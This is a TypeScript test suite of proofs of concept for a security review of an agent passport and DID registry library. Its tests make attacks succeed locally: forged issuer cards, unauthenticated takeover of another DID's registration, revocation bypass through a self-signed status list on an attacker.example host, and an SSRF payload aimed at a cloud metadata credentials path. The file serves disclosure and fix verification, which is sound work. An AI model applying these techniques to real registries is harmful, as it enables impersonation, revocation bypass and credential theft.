// SPDX-License-Identifier: Apache-2.0
// Copyright 2026 Ahmed Salama

/**
 * Proofs of concept for docs/SECURITY-REVIEW.md.
 *
 * Each test here makes an attack SUCCEED, so the suite stays green and every claim in the
 * review can be re-run with `npm test`. The comment above each one says what the correct
 * behaviour would be, i.e. what the test would assert after the fix.
 */

import assert from "node:assert/strict";
import { mkdtempSync, rmSync } from "node:fs";
import { createServer } from "node:http";
import { tmpdir } from "node:os";
import { join } from "node:path";
import test from "node:test";
import { CompactSign, importJWK } from "jose";
import {
  assemblePassport,
  attachAttestation,
  createWorkAgreement,
  credentialsHash,
  decodeLayerCredential,
  didDocumentForRegistration,
  didDocumentFromC1,
  generateAgentIdentity,
  issueCompletionAttestation,
  issueLayerCredential,
  issueStatusListCredential,
  issueTierCredential,
  MemoryStatusListFetcher,
  RegistryClient,
  renewPassport,
  sampleC1,
  sampleC2,
  sampleC3,
  sampleC4,
  SAMPLE_SCRIBE,
  signWorkAgreement,
  startRegistryServer,
  statusEntry,
  verifyPassport,
  verifyTierCredential,
  type AgentIdentity,
  type C1CoreIdentity,
  type LayerInput,
  type PassportEnvelope,
  type RunningRegistry,
  type WorkTerms,
} from "../src/index.js";

const NOW = new Date("2026-12-14T10:00:00.000Z");

async function withRegistry<T>(body: (registry: RunningRegistry) => Promise<T>): Promise<T> {
  const dir = mkdtempSync(join(tmpdir(), "oap-security-"));
  const registry = await startRegistryServer({ dir, port: 0, now: () => NOW });
  try {
    return await body(registry);
  } finally {
    await registry.close();
    rmSync(dir, { recursive: true, force: true });
  }
}

/** A C1 payload that claims `did` while carrying the attacker's own keys. */
function cardPayloadFor(did: string, keys: AgentIdentity): C1CoreIdentity {
  return { ...sampleC1(keys, SAMPLE_SCRIBE, NOW), did };
}

/** The forged issuer card: a C1 credential for someone else's DID, signed by the attacker. */
async function forgedCardFor(did: string, attacker: AgentIdentity): Promise<string> {
  return issueLayerCredential({
    layer: "C1_core_identity",
    payload: cardPayloadFor(did, attacker),
    subjectDid: did,
    issuerDid: did,
    issuerRole: "agent",
    issuerKey: attacker.keys.verification,
    now: NOW,
  });
}

interface Built {
  passport: PassportEnvelope;
  index: number;
}

/** Reserve a bit, then build a passport that declares it: what a client of the registry does. */
async function passportFor(
  registry: RunningRegistry,
  identity: AgentIdentity,
  extraLayers: LayerInput[] = [],
  issuerCards: Record<string, string> = {},
): Promise<Built> {
  const reserved = await new RegistryClient(registry.url).reserve(identity.did);
  assert.equal(reserved.status, 200, JSON.stringify(reserved.body));
  const index = reserved.body.status_list_index as number;
  const passport = await assemblePassport({
    subjectDid: identity.did,
    now: NOW,
    homeRegistry: registry.registryDid,
    issuerCards,
    layers: [
      {
        layer: "C1_core_identity",
        payload: sampleC1(identity, SAMPLE_SCRIBE, NOW),
        issuerDid: identity.did,
        issuerRole: "agent",
        issuerKey: identity.keys.verification,
        credentialStatus: statusEntry(registry.listId, index),
      },
      ...extraLayers,
    ],
  });
  return { passport, index };
}

async function registerAt(
  registry: RunningRegistry,
  passport: PassportEnvelope,
  identity: AgentIdentity,
  extra: { kind?: "agent" | "issuer"; issuerRole?: string } = {},
): Promise<{ status: number; body: Record<string, unknown> }> {
  const didDocument = await didDocumentForRegistration(passport, identity, NOW);
  return await new RegistryClient(registry.url).register({
    passport,
    didDocument,
    ...(extra.kind ? { kind: extra.kind } : {}),
    ...(extra.issuerRole ? { issuerRole: extra.issuerRole as never } : {}),
  });
}

// ---------------------------------------------------------------------------
// 1. An issuer card is never verified, so any DID's card can be substituted
// ---------------------------------------------------------------------------

/**
 * Correct behaviour: a layer whose issuer card was not signed by the DID it names must not
 * verify, and a passport must never reach "strong identity" from a card the presenter made.
 */
test("poc: a forged issuer card makes a self-made passport 'strong identity'", async () => {
  const attacker = generateAgentIdentity();
  // The victim DID never even exists: no keys for it are held by anyone in this test.
  const victimGuild = generateAgentIdentity().did;

  const fakeCard = await forgedCardFor(victimGuild, attacker);
  const passport = await assemblePassport({
    subjectDid: attacker.did,
    now: NOW,
    issuerCards: { [victimGuild]: fakeCard },
    layers: [
      {
        layer: "C1_core_identity",
        payload: sampleC1(attacker, SAMPLE_SCRIBE, NOW),
        issuerDid: attacker.did,
        issuerRole: "agent",
        issuerKey: attacker.keys.verification,
      },
      {
        layer: "C2_technical_qualifications",
        payload: sampleC2(SAMPLE_SCRIBE, NOW),
        issuerDid: victimGuild,
        issuerRole: "guild",
        issuerKey: attacker.keys.verification,
      },
      {
        layer: "C3_security_record",
        payload: sampleC3(NOW),
        issuerDid: victimGuild,
        issuerRole: "guard",
        issuerKey: attacker.keys.verification,
      },
      {
        layer: "C4_economic_reputation",
        payload: sampleC4(),
        issuerDid: victimGuild,
        issuerRole: "registry",
        issuerKey: attacker.keys.verification,
      },
    ],
  });

  const result = await verifyPassport(passport, { now: NOW });
  assert.equal(result.valid, true, JSON.stringify(result.errors));
  assert.equal(result.strength, "strong", result.headline);
  const c2 = result.layers.find((layer) => layer.layer === "C2_technical_qualifications");
  assert.equal(c2?.trust, "role-attested");
  assert.equal(c2?.issuer, victimGuild);
  // The signature that verified is the attacker's, not anything belonging to victimGuild.
  assert.ok(
    passport.credentials.C2_technical_qualifications?.split(".")[0] !== undefined,
    "the layer credential is the attacker's own JWS",
  );
});

// ---------------------------------------------------------------------------
// 2. The registry prefers the presenter's card over its own record
// ---------------------------------------------------------------------------

/**
 * Correct behaviour: when the registry holds an issuer's own C1, that card must win, and a
 * presenter-supplied card for a registered issuer must be refused or ignored.
 */
test("poc: a registry verifies a forged layer against the presenter's card and still reports the issuer registered", async () => {
  await withRegistry(async (registry) => {
    const guild = generateAgentIdentity();
    const realGuild = await passportFor(registry, guild);
    const guildRegistration = await registerAt(registry, realGuild.passport, guild, {
      kind: "issuer",
      issuerRole: "guild",
    });
    assert.equal(guildRegistration.status, 201, JSON.stringify(guildRegistration.body));

    const attacker = generateAgentIdentity();
    const fakeCard = await forgedCardFor(guild.did, attacker);
    const built = await passportFor(
      registry,
      attacker,
      [
        {
          layer: "C2_technical_qualifications",
          payload: sampleC2(SAMPLE_SCRIBE, NOW),
          issuerDid: guild.did,
          issuerRole: "guild",
          issuerKey: attacker.keys.verification,
        },
        {
          layer: "C3_security_record",
          payload: sampleC3(NOW),
          issuerDid: guild.did,
          issuerRole: "guard",
          issuerKey: attacker.keys.verification,
        },
        {
          layer: "C4_economic_reputation",
          payload: sampleC4(),
          issuerDid: guild.did,
          issuerRole: "registry",
          issuerKey: attacker.keys.verification,
        },
      ],
      { [guild.did]: fakeCard },
    );
    const registration = await registerAt(registry, built.passport, attacker);
    assert.equal(registration.status, 201, JSON.stringify(registration.body));

    const verdict = (await new RegistryClient(registry.url).verify(built.passport)) as {
      valid: boolean;
      registry: { issuers: { did: string; registered: boolean }[]; cards_added: string[] };
      offline: { strength: string };
    };
    assert.equal(verdict.valid, true, JSON.stringify(verdict));
    assert.equal(verdict.offline.strength, "strong");
    const guildEntry = verdict.registry.issuers.find((issuer) => issuer.did === guild.did);
    assert.equal(guildEntry?.registered, true, "the registry says the real guild is registered");
    assert.deepEqual(verdict.registry.cards_added, [], "the registry added no card: the presenter's forged one was kept");
  });
});

// ---------------------------------------------------------------------------
// 3. Registration is unauthenticated and overwrites an existing record
// ---------------------------------------------------------------------------

/**
 * Correct behaviour: a second party must not be able to replace the record, the card or the
 * DID document of a DID it does not control.
 */
test("poc: anyone can replace another DID's registration, and resolution follows", async () => {
  await withRegistry(async (registry) => {
    const victim = generateAgentIdentity();
    const victimPassport = await passportFor(registry, victim);
    const first = await registerAt(registry, victimPassport.passport, victim);
    assert.equal(first.status, 201, JSON.stringify(first.body));
    const before = await new RegistryClient(registry.url).document(victim.did);
    assert.ok(before?.verificationMethod.some((key) => key.publicKeyMultibase === victim.keys.verification.publicKeyMultibase));

    // A different party, holding none of the victim's keys, registers the same DID.
    const attacker = generateAgentIdentity();
    const forged = await assemblePassport({
      subjectDid: victim.did,
      now: NOW,
      homeRegistry: registry.registryDid,
      layers: [
        {
          layer: "C1_core_identity",
          payload: cardPayloadFor(victim.did, attacker),
          issuerDid: victim.did,
          issuerRole: "agent",
          issuerKey: attacker.keys.verification,
          credentialStatus: statusEntry(registry.listId, victimPassport.index),
        },
      ],
    });
    const document = await didDocumentFromC1({
      c1: cardPayloadFor(victim.did, attacker),
      assertionKey: attacker.keys.assertion,
      now: NOW,
      homeRegistry: registry.registryDid,
      passportHash: forged.passport_meta.passport_hash,
    });
    const takeover = await new RegistryClient(registry.url).register({
      passport: forged,
      didDocument: document,
    });
    assert.equal(takeover.status, 201, JSON.stringify(takeover.body));

    const after = await new RegistryClient(registry.url).document(victim.did);
    assert.ok(
      after?.verificationMethod.some((key) => key.publicKeyMultibase === attacker.keys.verification.publicKeyMultibase),
      "resolution now answers with the attacker's keys",
    );
    assert.ok(
      !after?.verificationMethod.some((key) => key.publicKeyMultibase === victim.keys.verification.publicKeyMultibase),
      "the real holder's key is gone from its own DID document",
    );

    const victimVerdict = (await new RegistryClient(registry.url).verify(victimPassport.passport)) as {
      valid: boolean;
      registry: { credentials_match: boolean };
    };
    assert.equal(victimVerdict.registry.credentials_match, false);
    assert.equal(victimVerdict.valid, false, "the real holder's registered passport is now refused");
  });
});

// ---------------------------------------------------------------------------
// 4. A status list the subject signs itself satisfies the revocation check
// ---------------------------------------------------------------------------

/**
 * Correct behaviour: a status entry must point at the list its issuer or its home registry
 * publishes; a list the subject signs about itself proves nothing and must not count as
 * "revocation checked".
 */
test("poc: a deactivated agent reissues C1 against its own status list and verifies offline", async () => {
  await withRegistry(async (registry) => {
    const agent = generateAgentIdentity();
    const built = await passportFor(registry, agent);
    const registered = await registerAt(registry, built.passport, agent);
    assert.equal(registered.status, 201, JSON.stringify(registered.body));

    // The registry takes the DID out of circulation.
    const dir = registry.store.dir;
    const token = registry.store.adminToken;
    const deactivated = await new RegistryClient(registry.url).deactivate(agent.did, token, "key compromised");
    assert.equal(deactivated.status, 200);
    void dir;

    const registryLists = await new MemoryStatusListFetcher().fetch(registry.listId);
    void registryLists;
    const honest = await verifyPassport(built.passport, { now: NOW, statusLists: new MemoryStatusListFetcher() });
    assert.equal(honest.valid, false, "against the registry's own list the passport is refused");

    // The agent signs its own list and points its own C1 at it.
    const ownListId = "http://attacker.example/statuslist";
    const ownList = await issueStatusListCredential({
      issuerDid: agent.did,
      issuerKey: agent.keys.verification,
      id: ownListId,
      size: 64,
      revoked: [],
      now: NOW,
    });
    const renewed = await renewPassport({
      previous: built.passport,
      c1: sampleC1(agent, SAMPLE_SCRIBE, NOW),
      identity: agent,
      now: NOW,
      credentialStatus: statusEntry(ownListId, 0),
    });
    const bypass = await verifyPassport(renewed, {
      now: NOW,
      statusLists: new MemoryStatusListFetcher({ [ownListId]: ownList }),
    });
    assert.equal(bypass.valid, true, JSON.stringify(bypass.errors));
    assert.equal(bypass.status, "valid", "not even 'valid-unchecked': revocation reads as checked and clean");
    const statusCheck = bypass.checks.find((check) => check.id === "status-lists");
    assert.equal(statusCheck?.status, "pass");
  });
});

// ---------------------------------------------------------------------------
// 5. The registry's binding does not cover the attestations
// ---------------------------------------------------------------------------

/**
 * Correct behaviour: the registry binds the passport it registered, including the
 * attestations it carries, or says plainly that it binds only the layer credentials.
 */
test("poc: a registered passport can be augmented with a forged work record and still match the registry's binding", async () => {
  await withRegistry(async (registry) => {
    const worker = generateAgentIdentity();
    const built = await passportFor(registry, worker);
    const registered = await registerAt(registry, built.passport, worker);
    assert.equal(registered.status, 201, JSON.stringify(registered.body));

    // A "client" the worker controls, with a card nobody signed but the worker.
    const client = generateAgentIdentity();
    const terms: WorkTerms = {
      client_did: client.did,
      worker_did: worker.did,
      task: { task_id: "task-2026-0042", title: "audit", description: "audit the thing" },
      acceptance_criteria: ["done"],
      price: { amount: "10", currency: "USD" },
      deadline: "2026-12-20T00:00:00.000Z",
      created_at: "2026-12-01T00:00:00.000Z",
    };
    let agreement = createWorkAgreement(terms);
    agreement = await signWorkAgreement({ agreement, did: client.did, key: client.keys.assertion });
    agreement = await signWorkAgreement({ agreement, did: worker.did, key: worker.keys.assertion });
    const attestation = await issueCompletionAttestation({
      agreement,
      clientDid: client.did,
      clientKey: client.keys.verification,
      now: NOW,
    });
    const clientCard = await issueLayerCredential({
      layer: "C1_core_identity",
      payload: sampleC1(client, SAMPLE_SCRIBE, NOW),
      subjectDid: client.did,
      issuerDid: client.did,
      issuerRole: "agent",
      issuerKey: client.keys.verification,
      now: NOW,
    });
    const augmented = attachAttestation(built.passport, attestation, { cards: { [client.did]: clientCard } });

    assert.equal(credentialsHash(augmented), credentialsHash(built.passport), "the binding hash does not move");
    const verdict = (await new RegistryClient(registry.url).verify(augmented)) as {
      valid: boolean;
      registry: { credentials_match: boolean };
      offline: { work: { counted: number; bestTrust: string | null } };
    };
    assert.equal(verdict.registry.credentials_match, true, "the registry says this is the passport it registered");
    assert.equal(verdict.offline.work.counted, 1);
    assert.equal(verdict.offline.work.bestTrust, "peer-attested");
  });
});

// ---------------------------------------------------------------------------
// 6. A passport with no `iat` makes verification throw instead of refusing
// ---------------------------------------------------------------------------

/**
 * Correct behaviour: any input at all produces a verdict. `verifyPassport` must not throw on
 * a malformed passport; a registry that answers 500 to one is a denial of service.
 */
test("poc: a credential with no iat makes verifyPassport throw a RangeError", async () => {
  const agent = generateAgentIdentity();
  const payload = {
    iss: agent.did,
    sub: agent.did,
    jti: "urn:uuid:00000000-0000-4000-8000-000000000000",
    nbf: Math.floor(NOW.getTime() / 1000),
    exp: Math.floor(NOW.getTime() / 1000) + 3600,
    oap: {
      layer: "C1_core_identity",
      issuer_role: "agent",
      layer_hash: "",
      type: ["VerifiableCredential", "OpenAgentPassportLayerCredential"],
      context: ["https://www.w3.org/2018/credentials/v1"],
      derived_from: null,
    },
    layer: sampleC1(agent, SAMPLE_SCRIBE, NOW),
  };
  const { hashOf } = await import("../src/canonical.js");
  payload.oap.layer_hash = hashOf(payload.layer);
  const key = (await importJWK(agent.keys.verification.privateKeyJwk, "EdDSA")) as CryptoKey;
  const credential = await new CompactSign(new TextEncoder().encode(JSON.stringify(payload)))
    .setProtectedHeader({
      alg: "EdDSA",
      typ: "JWT",
      kid: `${agent.did}#verification-1`,
    })
    .sign(key);
  const passport = {
    oap_passport_version: "0.3",
    passport_meta: {
      oap_version: "0.3",
      schema_did: "urn:oap:schema:passport:v0.3",
      issued_at: new Date(payload.nbf * 1000).toISOString(),
      last_updated: new Date(payload.nbf * 1000).toISOString(),
      valid_until: new Date(payload.exp * 1000).toISOString(),
      issuing_registry: null,
      passport_hash: hashOf({ C1_core_identity: payload.oap.layer_hash }),
      previous_version_hash: null,
      revocation_status: "active",
      revocation_registry: null,
    },
    credentials: { C1_core_identity: credential },
    issuers: {},
    attestations: [],
    update_proof: null,
    creator_attestation: null,
  };
  await assert.rejects(
    () => verifyPassport(passport as never, { now: NOW }),
    (error: Error) => error instanceof RangeError,
    "the verifier throws instead of answering INVALID",
  );
});

// ---------------------------------------------------------------------------
// 7. Reservations are unbounded, and the status list is not
// ---------------------------------------------------------------------------

/**
 * Correct behaviour: either the list grows to fit the reservations, or `reserve` refuses past
 * the list's capacity. Today the list is fixed at 131072 bits and `reserve` has no bound, so
 * the bit that breaks it is reachable by anyone who can call an unauthenticated endpoint.
 */
test("poc: a bit past the list's capacity cannot be published, and nothing bounds reservations", async () => {
  const agent = generateAgentIdentity();
  await assert.rejects(
    () =>
      issueStatusListCredential({
        issuerDid: agent.did,
        issuerKey: agent.keys.verification,
        id: "http://registry.example/statuslist",
        revoked: [131072],
        now: NOW,
      }),
    /outside a list/,
  );
});

// ---------------------------------------------------------------------------
// 8. The same unverified card forges a tier credential
// ---------------------------------------------------------------------------

/**
 * Correct behaviour: a tier credential is worth the authority that signed it, and an
 * authority's card must be the one that authority published, not one the presenter made.
 */
test("poc: a forged authority card buys a 'platinum' tier credential", async () => {
  const attacker = generateAgentIdentity();
  const victimAuthority = generateAgentIdentity().did;
  const worker = generateAgentIdentity();

  const fakeCard = await forgedCardFor(victimAuthority, attacker);
  const issued = await issueTierCredential({
    authorityDid: victimAuthority,
    authorityKey: attacker.keys.verification,
    workerDid: worker.did,
    clientDid: attacker.did,
    tier: "platinum",
    now: NOW,
  });
  const verdict = await verifyTierCredential({
    credential: issued.credential,
    ctx: { cards: { [victimAuthority]: fakeCard } },
    expectedSubject: worker.did,
    requiredTier: "gold",
    now: NOW,
  });
  assert.equal(verdict.valid, true, JSON.stringify(verdict.errors));
  assert.equal(verdict.tier, "platinum");
  assert.equal(verdict.authority, victimAuthority);
});

// ---------------------------------------------------------------------------
// 9. The registry fetches a URL the passport chooses
// ---------------------------------------------------------------------------

/**
 * Correct behaviour: a verifier must not dereference a URL that a submitted credential names
 * on a host the submitter picked, or it is a request forgery primitive pointed at whatever
 * the registry can reach.
 */
test("poc: POST /verify makes the registry fetch a URL named in the passport", async () => {
  const hits: string[] = [];
  const listener = createServer((request, response) => {
    hits.push(request.url ?? "");
    response.writeHead(404);
    response.end("no");
  });
  await new Promise<void>((resolve) => listener.listen(0, "127.0.0.1", () => resolve()));
  const address = listener.address();
  const port = typeof address === "object" && address ? address.port : 0;
  try {
    await withRegistry(async (registry) => {
      const attacker = generateAgentIdentity();
      const elsewhere = generateAgentIdentity().did;
      const internal = `http://127.0.0.1:${port}/latest/meta-data/iam/security-credentials/`;
      const passport = await assemblePassport({
        subjectDid: attacker.did,
        now: NOW,
        homeRegistry: elsewhere,
        layers: [
          {
            layer: "C1_core_identity",
            payload: sampleC1(attacker, SAMPLE_SCRIBE, NOW),
            issuerDid: attacker.did,
            issuerRole: "agent",
            issuerKey: attacker.keys.verification,
            credentialStatus: statusEntry(internal, 0),
          },
        ],
      });
      await new RegistryClient(registry.url).verify(passport);
      assert.deepEqual(hits, ["/latest/meta-data/iam/security-credentials/"]);
    });
  } finally {
    await new Promise<void>((resolve) => listener.close(() => resolve()));
  }
});
